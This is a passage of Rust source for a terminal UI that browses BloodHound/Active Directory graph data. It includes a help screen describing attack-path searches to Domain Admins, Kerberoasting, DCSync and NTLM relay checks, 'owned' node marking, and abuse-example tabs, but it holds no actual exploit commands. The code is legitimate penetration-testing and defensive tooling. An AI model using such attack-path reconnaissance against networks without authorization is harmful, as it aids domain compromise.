        UiClickAction::ClearInput(focus) => {
            ui_clear_input(graph, state, focus)?;
        }
        UiClickAction::OpenHelp => {
            ui_open_help(state);
        }
        UiClickAction::ShowEdges(id) => {
            ui_open_node(graph, state, id)?;
        }
        UiClickAction::ShowMemberOf(id) => {
            ui_show_user_member_of(graph, state, id)?;
        }
        UiClickAction::ShowSessions(id) => {
            ui_show_user_sessions(graph, state, id)?;
        }
        UiClickAction::ShowMembers(id) => {
            ui_show_group_members(graph, state, id)?;
        }
        UiClickAction::ToggleOwned(id) => {
            if state.owned_nodes.remove(&id) {
                state.message = format!("unmarked owned {}", graph.node_name(id));
            } else {
                state.owned_nodes.insert(id);
                state.message = format!("marked owned {}", graph.node_name(id));
            }
            graph
                .node(id)
                .with_context(|| format!("node {id} no longer exists"))?;
            graph.nodes[id as usize]
                .flags
                .set(NodeFlags::OWNED, state.owned_nodes.contains(&id));
            graph.rebuild_indexes()?;
            write_owned_nodes(cache, state.owned_nodes.iter().copied())?;
        }
        UiClickAction::RunQuery => {
            let query = state.query.clone();
            ui_run_query(graph, state, &query)?;
            state.message = "query executed".to_owned();
        }
        UiClickAction::InsertQueryFilter(filter) => {
            match insert_node_filter(
                &state.query,
                state.query_cursor,
                filter.kind,
                &filter.key,
                filter.value,
            ) {
                Ok(inserted) => {
                    state.query = inserted.query;
                    state.query_cursor = inserted.cursor;
                    state.focus = Some(UiFocus::Query);
                    state.message = format!("inserted {} filter", filter.key);
                }
                Err(error) => {
                    state.focus = Some(UiFocus::Query);
                    state.message = format!("filter not inserted: {error}");
                }
            }
        }
        UiClickAction::AddCustomQuery => {
            ui_start_custom_query_save(state);
        }
        UiClickAction::SaveCustomQuery => {
            ui_save_pending_custom_query(state)?;
        }
        UiClickAction::CancelCustomQuerySave => {
            ui_cancel_custom_query_save(state);
        }
        UiClickAction::RunCustomQuery(index) => {
            if let Some(entry) = state.custom_queries.get(index).cloned() {
                state.query = entry.query;
                state.query_cursor = ui_char_count(&state.query);
                let query = state.query.clone();
                ui_run_query(graph, state, &query)?;
                state.message = format!("ran custom query {}", entry.name);
            } else {
                state.message = "custom query no longer exists".to_owned();
            }
        }
        UiClickAction::RequestDeleteCustomQuery(index) => {
            state.remember_window();
            state.pending_custom_query_delete = Some(index);
            ui_show_custom_query_delete_confirmation(state);
        }
        UiClickAction::ConfirmDeleteCustomQuery => {
            ui_confirm_custom_query_delete(state)?;
        }
        UiClickAction::CancelDeleteCustomQuery => {
            ui_cancel_custom_query_delete(state);
        }
        UiClickAction::RunBlood => {
            ui_set_generated_blood_report(graph, state)?;
            state.message = "blood report loaded".to_owned();
        }
        UiClickAction::RunPath => {
            ui_run_path(graph, state, "")?;
            state.message = "path search executed".to_owned();
        }
        UiClickAction::OpenInputFieldNode(focus) => {
            ui_open_input_field_node(graph, state, focus)?;
        }
        UiClickAction::OpenSuggestion(index) => {
            if let Some(id) = state.suggestions.get(index).copied() {
                ui_apply_suggestion(graph, state, id)?;
            }
        }
        UiClickAction::RunPrebuilt(index) => {
            let searches = ui_prebuilt_searches();
            if let Some(search) = searches.get(index).copied() {
                ui_run_prebuilt_action(graph, state, search)?;
                state.message = format!("ran {}", search.title);
            }
        }
        UiClickAction::OpenNode(id) => {
            state.selected = Some(id);
            state.selected_edge = None;
            state.right_offset = 0;
            state.message = format!("selected {}", graph.node_name(id));
        }
        UiClickAction::SelectNode(id) => {
            state.selected = Some(id);
            state.selected_edge = None;
            state.right_offset = 0;
            state.message = format!("selected {}", graph.node_name(id));
        }
        UiClickAction::SelectEdge(id) => {
            let edge = graph
                .edge(id)
                .with_context(|| format!("edge {id} no longer exists"))?;
            state.selected_edge = Some(id);
            state.relationship_help_tab = UiRelationshipHelpTab::General;
            state.right_offset = 0;
            state.message = format!(
                "selected {} relation from {} to {}",
                ui_edge_display_kind(graph, id),
                graph.node_name(edge.src),
                graph.node_name(edge.dst)
            );
        }
        UiClickAction::ExpandHiddenRows { row, rows } => {
            ui_expand_hidden_rows(state, row, rows);
            state.message = "expanded hidden relationships".to_owned();
        }
        UiClickAction::SelectRelationshipHelpTab(tab) => {
            state.relationship_help_tab = tab;
            state.right_offset = 0;
            state.message = format!("opened relationship {} help", tab.label());
        }
        UiClickAction::ToggleColumn(column) => {
            state.expanded_column = if state.expanded_column == Some(column) {
                None
            } else {
                Some(column)
            };
            state.message = if state.expanded_column == Some(column) {
                format!("expanded {} column", ui_column_label(column))
            } else {
                "restored three-column view".to_owned()
            };
        }
        UiClickAction::ToggleOu(dn) => {
            if !state.expanded_ous.remove(&dn) {
                state.expanded_ous.insert(dn);
            }
            ui_map_ou_structure(graph, state);
        }
        UiClickAction::ToggleDirectoryObjectFilter(filter) => {
            state.toggle_directory_object_filter(filter);
            ui_map_ou_structure(graph, state);
            state.message = format!("{} filter toggled", filter.label().to_ascii_lowercase());
        }
        UiClickAction::ToggleAllDirectoryBranches => {
            let directories = ui_directory_dns(graph);
            if !directories.is_empty()
                && directories.iter().all(|dn| state.expanded_ous.contains(dn))
            {
                state.expanded_ous.clear();
                state.message = "folded all directory branches".to_owned();
            } else {
                state.expanded_ous = directories;
                state.message = "unfolded all directory branches".to_owned();
            }
            ui_map_ou_structure(graph, state);
        }
    }
    if preserve_center_offset {
        state.center_offset = center_offset.min(state.center_lines.len().saturating_sub(1));
    }
    Ok(())
}

fn ui_click_action_changes_window(state: &UiState, action: &UiClickAction) -> bool {
    matches!(
        action,
        UiClickAction::OpenHelp
            | UiClickAction::ShowEdges(_)
            | UiClickAction::ShowMemberOf(_)
            | UiClickAction::ShowSessions(_)
            | UiClickAction::ShowMembers(_)
            | UiClickAction::RunQuery
            | UiClickAction::RunCustomQuery(_)
            | UiClickAction::RunBlood
            | UiClickAction::RunPath
            | UiClickAction::OpenSuggestion(_)
            | UiClickAction::RunPrebuilt(_)
            | UiClickAction::OpenNode(_)
            | UiClickAction::SelectNode(_)
            | UiClickAction::SelectEdge(_)
            | UiClickAction::ExpandHiddenRows { .. }
            | UiClickAction::SelectRelationshipHelpTab(_)
            | UiClickAction::ToggleColumn(_)
            | UiClickAction::ToggleOu(_)
            | UiClickAction::ToggleDirectoryObjectFilter(_)
            | UiClickAction::ToggleAllDirectoryBranches
    ) || matches!(
        action,
        UiClickAction::OpenInputFieldNode(focus)
            if !ui_input_value(state, *focus).trim().is_empty()
    )
}

fn handle_ui_scroll(graph: &Graph, state: &mut UiState, column: UiColumn, delta: i32) {
    let amount = delta.unsigned_abs() as usize * 3;
    let scroll_down = delta < 0;
    match column {
        UiColumn::Left => {
            let (left_width, _, _) = ui_active_layout_widths(state);
            let max = ui_left_panel(graph, state, left_width).len();
            state.left_offset = ui_scrolled_offset(state.left_offset, amount, scroll_down, max);
        }
        UiColumn::Center => {
            state.center_offset = ui_scrolled_offset(
                state.center_offset,
                amount,
                scroll_down,
                state.center_lines.len(),
            )
        }
        UiColumn::Right => {
            let max = ui_right_panel(graph, state).len();
            state.right_offset = ui_scrolled_offset(state.right_offset, amount, scroll_down, max);
        }
    }
}

fn ui_scrolled_offset(current: usize, amount: usize, down: bool, max: usize) -> usize {
    if down {
        current.saturating_add(amount).min(max.saturating_sub(1))
    } else {
        current.saturating_sub(amount)
    }
}

fn ui_body_height(state: &UiState) -> usize {
    let clicked_footer =
        ui_wrap_prefixed_line("Clicked: ", &state.clicked_line, state.terminal_width, 4);
    state
        .terminal_height
        .saturating_sub(5 + clicked_footer.len())
        .max(1)
}

fn ui_center_page_size(state: &UiState) -> usize {
    ui_body_height(state).saturating_sub(1).max(1)
}

fn ui_set_error(state: &mut UiState, error: anyhow::Error) {
    state.message = error.to_string();
    let detail = format!("{error:?}");
    state.set_center("Error", ui_lines_from_text(&detail), UiStats::default());
}

fn ui_expand_hidden_rows(state: &mut UiState, row: usize, rows: Vec<UiSpanLine>) {
    if row >= state.center_lines.len() || rows.is_empty() {
        return;
    }

    let inserted = rows.len();
    let delta = inserted.saturating_sub(1);
    let inserted_lines = rows
        .iter()
        .map(|line| line.text.clone())
        .collect::<Vec<_>>();
    state.center_lines.splice(row..=row, inserted_lines);

    let mut next_spans = BTreeMap::new();
    for (idx, spans) in std::mem::take(&mut state.center_spans) {
        if idx < row {
            next_spans.insert(idx, spans);
        } else if idx > row {
            next_spans.insert(idx + delta, spans);
        }
    }
    for (offset, line) in rows.into_iter().enumerate() {
        if !line.spans.is_empty() {
            next_spans.insert(row + offset, line.spans);
        }
    }
    state.center_spans = next_spans;

    let mut next_clicks = BTreeMap::new();
    for (idx, action) in std::mem::take(&mut state.center_clicks) {
        if idx < row {
            next_clicks.insert(idx, action);
        } else if idx > row {
            let shifted = idx + delta;
            next_clicks.insert(shifted, ui_click_action_rebased(action, shifted));
        }
    }
    state.center_clicks = next_clicks;
}

fn ui_click_action_rebased(action: UiClickAction, row: usize) -> UiClickAction {
    match action {
        UiClickAction::ExpandHiddenRows { rows, .. } => {
            UiClickAction::ExpandHiddenRows { row, rows }
        }
        other => other,
    }
}

fn ui_refresh_terminal_size(state: &mut UiState) {
    let (width, height) = terminal_size();
    state.terminal_width = width;
    state.terminal_height = height;
    state.message = format!("terminal size refreshed: {width}x{height}");
}

fn read_ui_event() -> Result<UiEvent> {
    let Some(value) = read_ui_byte()? else {
        return Ok(UiEvent::Noop);
    };
    match value {
        3 => Ok(UiEvent::CtrlC),
        26 => Ok(UiEvent::Undo),
        b'\r' | b'\n' => Ok(UiEvent::Enter),
        8 | 127 => Ok(UiEvent::Backspace),
        27 => read_escape_event(),
        value if value.is_ascii() && !value.is_ascii_control() => Ok(UiEvent::Key(value as char)),
        _ => Ok(UiEvent::Escape),
    }
}

fn read_ui_byte() -> Result<Option<u8>> {
    let mut byte = [0u8; 1];
    match io::stdin().read(&mut byte) {
        Ok(0) => Ok(None),
        Ok(_) => Ok(Some(byte[0])),
        Err(error) if error.kind() == io::ErrorKind::Interrupted => Ok(None),
        Err(error) => Err(error.into()),
    }
}

fn read_escape_event() -> Result<UiEvent> {
    let mut bytes = Vec::new();
    let Some(first) = read_ui_byte()? else {
        return Ok(UiEvent::Escape);
    };
    if first != b'[' {
        return Ok(UiEvent::Escape);
    }
    loop {
        let Some(next) = read_ui_byte()? else {
            return Ok(UiEvent::Escape);
        };
        bytes.push(next);
        if matches!(next, b'M' | b'm' | b'A' | b'B' | b'C' | b'D' | b'~') {
            break;
        }
        if bytes.len() > 64 {
            return Ok(UiEvent::Escape);
        }
    }
    parse_escape_event(&bytes)
}

fn parse_escape_event(bytes: &[u8]) -> Result<UiEvent> {
    let text = String::from_utf8_lossy(bytes);
    if let Some(rest) = text.strip_prefix('<') {
        let final_down = text.ends_with('M');
        let rest = rest.trim_end_matches(['M', 'm']);
        let parts = rest.split(';').collect::<Vec<_>>();
        if parts.len() == 3 {
            let button = parts[0].parse::<u16>().unwrap_or(0);
            let x = parts[1].parse::<usize>().unwrap_or(1);
            let y = parts[2]
                .parse::<usize>()
                .unwrap_or(1)
                .saturating_add(UI_MOUSE_Y_OFFSET);
            if button == 64 {
                return Ok(UiEvent::Wheel { x, y, delta: 1 });
            }
            if button == 65 {
                return Ok(UiEvent::Wheel { x, y, delta: -1 });
            }
            if final_down {
                return Ok(UiEvent::Click { x, y });
            }
            return Ok(UiEvent::Noop);
        }
    }
    match text.as_ref() {
        "5~" => Ok(UiEvent::ScrollCenterPage(-1)),
        "6~" => Ok(UiEvent::ScrollCenterPage(1)),
        "A" => Ok(UiEvent::Wheel {
            x: 1,
            y: 1,
            delta: 1,
        }),
        "B" => Ok(UiEvent::Wheel {
            x: 1,
            y: 1,
            delta: -1,
        }),
        "C" => Ok(UiEvent::MoveCursor(1)),
        "D" => Ok(UiEvent::MoveCursor(-1)),
        _ => Ok(UiEvent::Escape),
    }
}

fn ui_char_count(value: &str) -> usize {
    value.chars().count()
}

fn ui_display_width(value: &str) -> usize {
    value.chars().map(ui_terminal_char_width).sum()
}

fn ui_terminal_char_width(ch: char) -> usize {
    match ch {
        '🩸' | '💀' | '🐧' | '🪟' | '🔁' | '🔗' | '👥' | '💻' => 2,
        _ => 1,
    }
}

fn ui_display_byte_index(value: &str, columns: usize) -> usize {
    let mut consumed = 0;
    for (index, ch) in value.char_indices() {
        let next = consumed + ui_terminal_char_width(ch);
        if next > columns {
            return index;
        }
        consumed = next;
        if consumed == columns {
            return index + ch.len_utf8();
        }
    }
    value.len()
}

fn ui_byte_index(value: &str, cursor: usize) -> usize {
    value
        .char_indices()
        .nth(cursor)
        .map(|(idx, _)| idx)
        .unwrap_or(value.len())
}

fn ui_insert_at_cursor(value: &mut String, cursor: &mut usize, ch: char) {
    let clamped = (*cursor).min(ui_char_count(value));
    let byte_idx = ui_byte_index(value, clamped);
    value.insert(byte_idx, ch);
    *cursor = clamped + 1;
}

fn ui_backspace_at_cursor(value: &mut String, cursor: &mut usize) {
    let clamped = (*cursor).min(ui_char_count(value));
    if clamped == 0 {
        *cursor = 0;
        return;
    }
    let start = ui_byte_index(value, clamped - 1);
    let end = ui_byte_index(value, clamped);
    value.replace_range(start..end, "");
    *cursor = clamped - 1;
}

fn ui_move_input_cursor(state: &mut UiState, delta: i32) {
    let Some(focus) = state.focus else {
        return;
    };
    let max = ui_input_value(state, focus).chars().count();
    let cursor = ui_input_cursor_mut(state, focus);
    if delta < 0 {
        *cursor = cursor.saturating_sub(delta.unsigned_abs() as usize);
    } else {
        *cursor = cursor.saturating_add(delta as usize).min(max);
    }
    state.message = format!("cursor moved in {}", focus.label());
}

fn ui_clamp_input_cursor(state: &mut UiState, focus: UiFocus) {
    let max = ui_input_value(state, focus).chars().count();
    let cursor = ui_input_cursor_mut(state, focus);
    *cursor = (*cursor).min(max);
}

fn ui_input_value(state: &UiState, focus: UiFocus) -> &str {
    match focus {
        UiFocus::Query => &state.query,
        UiFocus::CustomQueryName => &state.custom_query_name,
        UiFocus::Search => &state.search,
        UiFocus::PathFrom => &state.path_from,
        UiFocus::PathTo => &state.path_to,
    }
}

fn ui_input_cursor(state: &UiState, focus: UiFocus) -> usize {
    match focus {
        UiFocus::Query => state.query_cursor,
        UiFocus::CustomQueryName => state.custom_query_name_cursor,
        UiFocus::Search => state.search_cursor,
        UiFocus::PathFrom => state.path_from_cursor,
        UiFocus::PathTo => state.path_to_cursor,
    }
}

fn ui_input_cursor_mut(state: &mut UiState, focus: UiFocus) -> &mut usize {
    match focus {
        UiFocus::Query => &mut state.query_cursor,
        UiFocus::CustomQueryName => &mut state.custom_query_name_cursor,
        UiFocus::Search => &mut state.search_cursor,
        UiFocus::PathFrom => &mut state.path_from_cursor,
        UiFocus::PathTo => &mut state.path_to_cursor,
    }
}

fn ui_clear_input(graph: &Graph, state: &mut UiState, focus: UiFocus) -> Result<()> {
    state.focus = Some(focus);
    match focus {
        UiFocus::Query => {
            state.query.clear();
            state.query_cursor = 0;
        }
        UiFocus::CustomQueryName => {
            state.custom_query_name.clear();
            state.custom_query_name_cursor = 0;
        }
        UiFocus::Search => {
            state.search.clear();
            state.search_cursor = 0;
            state.suggestions.clear();
        }
        UiFocus::PathFrom => {
            state.path_from.clear();
            state.path_from_cursor = 0;
            state.suggestions.clear();
        }
        UiFocus::PathTo => {
            state.path_to.clear();
            state.path_to_cursor = 0;
            state.suggestions.clear();
        }
    }
    state.message = format!("cleared {}", focus.label());
    if focus == UiFocus::Search {
        let ids = state.suggestions.clone();
        ui_set_center_nodes(graph, state, "Search cleared", &ids)?;
    }
    Ok(())
}

fn ui_help_lines() -> Vec<String> {
    let mut lines = vec![VERSION_DISPLAY.to_owned()];
    lines.extend(
        [
            "",
            "Purpose:",
            "  Explore imported BloodHound/AD graph data from one terminal UI.",
            "  Use search/autocomplete for objects, queries for filtered results, path finding",
            "  for attack routes, pre-built searches for common checks, and Blood report for",
            "  a generated assessment summary.",
            "",
            "Layout:",
            "  Top bar       Global query input, run button, and custom-query save controls.",
            "  Left column   Search, path inputs, autocomplete, Blood report, custom and pre-built searches.",
            "  Center column Results, paths, reports, errors, and this help.",
            "  Right column  Selected object or relationship details and context actions.",
            "",
            "Query bar buttons:",
            "  Query field        Click the text after 'Query:' to edit the graph query.",
            "  [X]                Clear the query field.",
            "  [▶RUN QUERY]       Execute the current query and show nodes, edges, paths, or rows.",
            "  [ADD TO CUSTOM QUERIES]  Save the current query under a custom name.",
            "  [SAVE] / [CANCEL]  Save or discard a name entered for a pending custom query.",
            "",
            "Column headers:",
            "  🔁                 Toggle that column between three-column and full-width mode.",
            "",
            "Blood report:",
            "  [🩸BLOOD🩸]         Generate the Blood report in the center column.",
            "  Report sections    Include domain admins, high-value paths, ADCS summary, trusts,",
            "                     delegation, RBCD, DCSync, LAPS, ACLs, and stats.",
            "  [!!] markers       Show objects currently marked owned.",
            "  Hidden rows        Click '... N similar relationships were hidden ...' to expand them.",
            "",
            "Query examples:",
            "  nodes(kind=User, enabled=true, hasspn=true)",
            "      List enabled Kerberoastable users.",
            "  nodes(kind=Computer, enabled=true)",
            "      List enabled computers.",
            "  nodes(kind=User, samaccountname~=\"pedro\")",
            "      Case-insensitive substring match on any scalar node attribute.",
            "  nodes(kind=User, logoncount>=10)",
            "      Numeric comparison using >, <, >=, or <=.",
            "  MATCH (u:User) WHERE u.logoncount >= 10 RETURN u LIMIT 25",
            "      Apply the same numeric comparisons in Cypher WHERE predicates.",
            "  edges(kind=GenericAll)",
            "      List GenericAll relationships.",
            "  edges(kind in [AdminTo, CanRDP, CanPSRemote, ExecuteDCOM])",
            "      List local/admin remote-management style edges.",
            "  MATCH p=shortestPath((u:User)-[*1..8]->(g:Group)) RETURN p LIMIT 25",
            "      Run a Cypher-like shortest path query when supported by the query engine.",
            "  pb Find Principals with DCSync Rights",
            "      Run a pre-built search from the query field.",
            "",
            "Left column search:",
            "  term field         Type part of a name, SID, DN, or object id.",
            "  term [X]           Clear search input and center search results.",
            "  Autocomplete rows  Click a match to select/open it. Ranking is Domain, User,",
            "                     Computer, then other object kinds.",
            "  Enter              With search focused, opens/runs the current search action.",
            "",
            "Path finding:",
            "  from field         Source object. You can type a name, SID, DN, id, or use autocomplete.",
            "  to field           Target object. Same accepted values as from.",
            "  [▶RUN PATH FIND]   Find shortest attack paths from from -> to, max depth 8, limit 25.",
            "  Example from       ALICE@CORP.LOCAL",
            "  Example to         DOMAIN ADMINS@CORP.LOCAL",
            "  Path results       Click object/relationship spans in a path to inspect them.",
            "",
            "Pre-built searches:",
            "  Custom Queries       Saved in ~/.abh/custom_queries.json and shown before built-ins.",
            "                       Click a name to run it or [X] to delete it.",
            "  Click any pre-built search in the left column to run it.",
            "  Specialized searches place pb \"Search title\" in Query; rerunning it is identical.",
            "  Simple searches place their complete native query in Query.",
            "  Domain Information     AD directory map, high-value locations, trusts, admins.",
            "  Dangerous Privileges   DCSync, foreign membership, ACLs, local admin, sessions.",
            "  Kerberos Interaction   Kerberoastable and AS-REP roastable users.",
            "  Shortest Paths         Common attack paths to high-value or admin targets.",
            "  Certificate Services   ADCS hierarchy, ESC checks, enrollment, CA management.",
            "  Directory Hygiene      Password, stale, disabled, delegation, and OS checks.",
            "  NTLM Relay Attacks     Relay exposure and signing/channel-binding checks.",
            "",
            "Center column results:",
            "  Node rows          Click a node name to select it and update the right pane.",
            "  Edge rows          Click relationship names to select the edge and open help tabs.",
            "  Path rows          Click node or edge spans inside the path.",
            "  Directory filters  Toggle Users, Computers, Groups, or Fold/Unfold all at the top of the Map OU structure.",
            "  Directory rows     Shows custom OUs plus Users, Computers, and Domain Controllers; click rows to expand/collapse.",
            "  Hidden summaries   Click compressed relationship summaries to reveal hidden rows.",
            "  Scrolling          Mouse wheel scrolls the column under the pointer.",
            "",
            "Right column object buttons:",
            "  [🔗SHOW EDGES]     Show selected object identity plus incoming/outgoing edges.",
            "  [👥MEMBER OF]      For users, show recursive group membership.",
            "  [💻SESSIONS]       For users, show computers where the user has sessions.",
            "  [👥MEMBERS]        For groups, show recursive members.",
            "  [💀OWNED💀]         Toggle selected object as owned; saved to the UI cache.",
            "  [💀OWNED💀] marked  Indicates the selected object is already marked owned.",
            "",
            "Right column relationship help:",
            "  [GENERAL]          What the selected relationship means.",
            "  [🐧LINUX ABUSE]    Linux tooling and command examples when available.",
            "  [🪟WINDOWS ABUSE]  Windows/PowerShell abuse examples when available.",
            "  [OPSEC]            Detection and operational notes.",
            "  [REFERENCES]       Source references and further reading.",
            "",
            "Keyboard:",
            "  h                  Open this help when no input field is focused.",
            "  Ctrl+Z             Return to the previous UI view (one step).",
            "  q                  Quit when no input field is focused.",
            "  Enter              Run focused query/search/path action.",
            "  Backspace          Edit focused input.",
            "  Esc                Clear focus.",
            "  PageUp/PageDown    Scroll the center column by one visible page.",
            "  r                  Refresh terminal size.",
        ]
        .into_iter()
        .map(str::to_owned),
    );
    lines
}

fn ui_open_help(state: &mut UiState) {
    state.expanded_column = None;
    state.set_center("Help", ui_help_lines(), UiStats::default());
    state.message = "help loaded".to_owned();
}

fn render_ui(graph: &Graph, state: &mut UiState) -> Result<()> {
    state.refresh_terminal_size_if_changed();
    let width = state.terminal_width;
    let height = state.terminal_height;
    let (left_width, center_width, right_width) = ui_active_layout_widths(state);
    let clicked_footer = ui_wrap_prefixed_line("Clicked: ", &state.clicked_line, width, 4);
    let body_height = ui_body_height(state);
    let left = if state
        .expanded_column
        .is_some_and(|column| column != UiColumn::Left)
    {
        Vec::new()
    } else {
        ui_left_panel(graph, state, left_width)
    };
    let right = if state
        .expanded_column
        .is_some_and(|column| column != UiColumn::Right)
    {
        Vec::new()
    } else {
        ui_right_panel_rows(graph, state)
    };
    state.left_offset = state.left_offset.min(left.len().saturating_sub(1));
    state.right_offset = state.right_offset.min(right.len().saturating_sub(1));
    state.center_offset = state
        .center_offset
        .min(state.center_lines.len().saturating_sub(1));
    let center = if state
        .expanded_column
        .is_some_and(|column| column != UiColumn::Center)
    {
        Vec::new()
    } else {
        ui_center_panel(state, body_height)
    };
    state.hitboxes.clear();

    let mut out = String::new();
    out.push_str(UI_ANSI_BG_BLACK);
    out.push_str(&ui_ansi_fg(UI_COLOR_DEFAULT));
    out.push_str("\x1b[22m\x1b[H");
    let header_line = ui_header_line(graph, width);
    add_header_hitboxes(state, &header_line, width);
    push_screen_line(&mut out, 1, width, &header_line);
    let query_line = ui_query_line(state, width);
    add_top_hitboxes(state, &query_line, width);
    push_screen_line(&mut out, 2, width, &query_line);
    push_screen_line(&mut out, 3, width, &"-".repeat(width));

    let (left_x1, left_x2, center_x1, center_x2, right_x1, right_x2) =
        if let Some(column) = state.expanded_column {
            match column {
                UiColumn::Left => (1, width, 0, 0, 0, 0),
                UiColumn::Center => (0, 0, 1, width, 0, 0),
                UiColumn::Right => (0, 0, 0, 0, 1, width),
            }
        } else {
            let left_x1 = 1;
            let left_x2 = left_width;
            let center_x1 = left_width + 4;
            let center_x2 = center_x1 + center_width.saturating_sub(1);
            let right_x1 = center_x2 + 4;
            (left_x1, left_x2, center_x1, center_x2, right_x1, width)
        };
    for row in 0..body_height {
        let screen_y = 4 + row;
        let left_idx = state.left_offset + row;
        let left_line = left.get(left_idx);
        let left_content = left_line.map(|line| line.text.as_str()).unwrap_or("");
        let left_display_line = ui_column_display_line(left_content, row, left_width);
        let center_content = center.get(row).map(String::as_str).unwrap_or("");
        let center_line = ui_column_display_line(center_content, row, center_width);
        let right_idx = state.right_offset + row;
        let right_panel_line = right.get(right_idx);
        let right_content = right_panel_line
            .map(|line| line.text.as_str())
            .unwrap_or("");
        let right_line = ui_column_display_line(right_content, row, right_width);
        let right_filter = (state.focus == Some(UiFocus::Query))
            .then(|| right_panel_line.and_then(|line| line.action.clone()))
            .flatten()
            .and_then(|action| match action {
                UiClickAction::InsertQueryFilter(filter) => Some(filter),
                _ => None,
            });
        if let Some(line) = left_line {
            if !line.text.trim().is_empty() {
                state.hitboxes.push(ui_hitbox(
                    left_x1,
                    left_x2,
                    screen_y,
                    screen_y,
                    UiClickAction::DisplayOnly,
                    line.text.as_str(),
                ));
            }
            if let Some(action) = &line.action {
                state.hitboxes.push(ui_hitbox(
                    left_x1,
                    left_x2,
                    screen_y,
                    screen_y,
                    action.clone(),
                    line.text.as_str(),
                ));
            }
            for span in &line.spans {
                state.hitboxes.push(ui_hitbox(
                    left_x1 + span.x1.saturating_sub(1),
                    left_x1 + span.x2.saturating_sub(1),
                    screen_y,
                    screen_y,
                    span.action.clone(),
                    &span.label,
                ));
            }
            if let Some((focus, pos)) = ui_left_clear_position(line.text.as_str()) {
                state.hitboxes.push(ui_hitbox(
                    pos + 1,
                    pos + 3,
                    screen_y,
                    screen_y,
                    UiClickAction::ClearInput(focus),
                    line.text.as_str(),
                ));
            }
        }
        if !center_line.trim().is_empty() {
            state.hitboxes.push(ui_hitbox(
                center_x1,
                center_x2,
                screen_y,
                screen_y,
                UiClickAction::DisplayOnly,
                &center_line,
            ));
        }
        if row > 0 {
            let center_idx = state.center_offset + row - 1;
            if let Some(action) = state.center_clicks.get(&center_idx) {
                state.hitboxes.push(ui_hitbox(
                    center_x1,
                    center_x2,
                    screen_y,
                    screen_y,
                    action.clone(),
                    &center_line,
                ));
            }
            if let Some(spans) = state.center_spans.get(&center_idx) {
                for span in spans {
                    if matches!(&span.action, UiClickAction::DisplayOnly) {
                        continue;
                    }
                    state.hitboxes.push(ui_hitbox(
                        center_x1 + span.x1.saturating_sub(1),
                        center_x1 + span.x2.saturating_sub(1),
                        screen_y,
                        screen_y,
                        span.action.clone(),
                        &span.label,
                    ));
                }
            }
        }
        if !right_line.trim().is_empty() {
            state.hitboxes.push(ui_hitbox(
                right_x1,
                right_x2,
                screen_y,
                screen_y,
                UiClickAction::DisplayOnly,
                &right_line,
            ));
            if let Some(filter) = right_filter.clone() {
                if let Some(colon) = right_content.find(':') {
                    let label_width = ui_display_width(&right_content[..colon]);
                    if label_width > 0 {
                        state.hitboxes.push(ui_hitbox(
                            right_x1,
                            right_x1
                                + label_width
                                    .saturating_sub(1)
                                    .min(right_width.saturating_sub(1)),
                            screen_y,
                            screen_y,
                            UiClickAction::InsertQueryFilter(filter),
                            &right_content[..colon],
                        ));
                    }
                }
            }
            let trimmed_right = right_content.trim();
            if let Some(tab) = UiRelationshipHelpTab::from_button(trimmed_right) {
                state.hitboxes.push(ui_hitbox(
                    right_x1,
                    right_x2,
                    screen_y,
                    screen_y,
                    UiClickAction::SelectRelationshipHelpTab(tab),
                    &right_line,
                ));
            } else if trimmed_right == "[🔗SHOW EDGES]" {
                if let Some(id) = state.selected {
                    state.hitboxes.push(ui_hitbox(
                        right_x1,
                        right_x2,
                        screen_y,
                        screen_y,
                        UiClickAction::ShowEdges(id),
                        &right_line,
                    ));
                }
            } else if trimmed_right == "[👥MEMBER OF]" {
                if let Some(id) = state.selected {
                    state.hitboxes.push(ui_hitbox(
                        right_x1,
                        right_x2,
                        screen_y,
                        screen_y,
                        UiClickAction::ShowMemberOf(id),
                        &right_line,
                    ));
                }
            } else if trimmed_right == "[💻SESSIONS]" {
                if let Some(id) = state.selected {
                    state.hitboxes.push(ui_hitbox(
                        right_x1,
                        right_x2,
                        screen_y,
                        screen_y,
                        UiClickAction::ShowSessions(id),
                        &right_line,
                    ));
                }
            } else if trimmed_right == "[👥MEMBERS]" {
                if let Some(id) = state.selected {
                    state.hitboxes.push(ui_hitbox(
                        right_x1,
                        right_x2,
                        screen_y,
                        screen_y,
                        UiClickAction::ShowMembers(id),
                        &right_line,
                    ));
                }
            } else if trimmed_right.starts_with("[💀OWNED💀]") {
                if let Some(id) = state.selected {
                    state.hitboxes.push(ui_hitbox(
                        right_x1,
                        right_x2,
                        screen_y,
                        screen_y,
                        UiClickAction::ToggleOwned(id),
                        &right_line,
                    ));
                }
            }
        }
        if row == 0 {
            for (column, x1, x2, column_width) in [
                (UiColumn::Left, left_x1, left_x2, left_width),
                (UiColumn::Center, center_x1, center_x2, center_width),
                (UiColumn::Right, right_x1, right_x2, right_width),
            ] {
                if column_width == 0 {
                    continue;
                }
                let toggle_width = ui_display_width(UI_COLUMN_TOGGLE_BUTTON).min(column_width);
                state.hitboxes.push(ui_hitbox(
                    x2.saturating_sub(toggle_width.saturating_sub(1)).max(x1),
                    x2,
                    screen_y,
                    screen_y,
                    UiClickAction::ToggleColumn(column),
                    UI_COLUMN_TOGGLE_BUTTON,
                ));
            }
        }
        let body_line = match state.expanded_column {
            Some(UiColumn::Left) => ui_pad(&left_display_line, width),
            Some(UiColumn::Center) => ui_pad(&center_line, width),
            Some(UiColumn::Right) => ui_pad(&right_line, width),
            None => format!(
                "{} | {} | {}",
                ui_pad(&left_display_line, left_width),
                ui_pad(&center_line, center_width),
                ui_pad(&right_line, right_width)
            ),
        };
        let mut style_spans = if center_width > 0 && row > 0 {
            let center_idx = state.center_offset + row - 1;
            state
                .center_spans
                .get(&center_idx)
                .map(|spans| ui_screen_style_spans(spans, center_x1, center_width))
                .unwrap_or_default()
        } else {
            Vec::new()
        };
        if row == 0 {
            style_spans.extend(ui_column_header_style_spans(
                left_content,
                left_x1,
                left_width,
                UI_COLOR_SECTION,
            ));
            style_spans.extend(ui_column_header_style_spans(
                center_content,
                center_x1,
                center_width,
                UI_COLOR_TITLE,
            ));
            style_spans.extend(ui_column_header_style_spans(
                right_content,
                right_x1,
                right_width,
                UI_COLOR_SECTION,
            ));
        }
        style_spans.extend(ui_center_help_style_spans(
            state,
            center_content,
            center_x1,
            center_width,
        ));
        style_spans.extend(ui_right_help_style_spans(
            graph,
            state,
            right_content,
            right_x1,
            right_width,
        ));
        if right_filter.is_some() {
            if let Some(colon) = right_content.find(':') {
                let label_width = ui_display_width(&right_content[..colon]).min(right_width);
                if label_width > 0 {
                    style_spans.push(UiStyleSpan {
                        x1: right_x1,
                        x2: right_x1 + label_width - 1,
